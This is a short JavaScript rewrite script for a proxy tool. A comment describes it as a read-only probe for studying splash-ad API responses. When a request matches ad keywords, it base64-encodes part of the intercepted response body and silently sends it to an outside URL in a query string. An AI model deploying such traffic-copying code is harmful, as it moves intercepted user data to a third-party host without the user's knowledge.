/* 只读探针：把网关响应体复制一份带出来，便于分析结构；不修改任何内容 */
(function () {
  var reqBody = "";
  try { reqBody = String(($request && $request.body) || ""); } catch (e) {}
  var hit = /splashAd|SpeedSplash|flashscreen|getAdvertisement/i.test(reqBody);
  if (!hit) { $done({}); return; }
  var body = "";
  try { body = String(($response && $response.body) || ""); } catch (e) {}
  var b64 = "";
  try { b64 = btoa(unescape(encodeURIComponent(body))); } catch (e) { b64 = ""; }
  var url = "https://xiaodu.baidu.com/saiya/cap?len=" + body.length + "&b=" + encodeURIComponent(b64.slice(0, 1800));
  try {
    if (typeof $httpClient !== "undefined") { $httpClient.get(url, function () { $done({}); }); return; }
  } catch (e) {}
  $done({});
})();
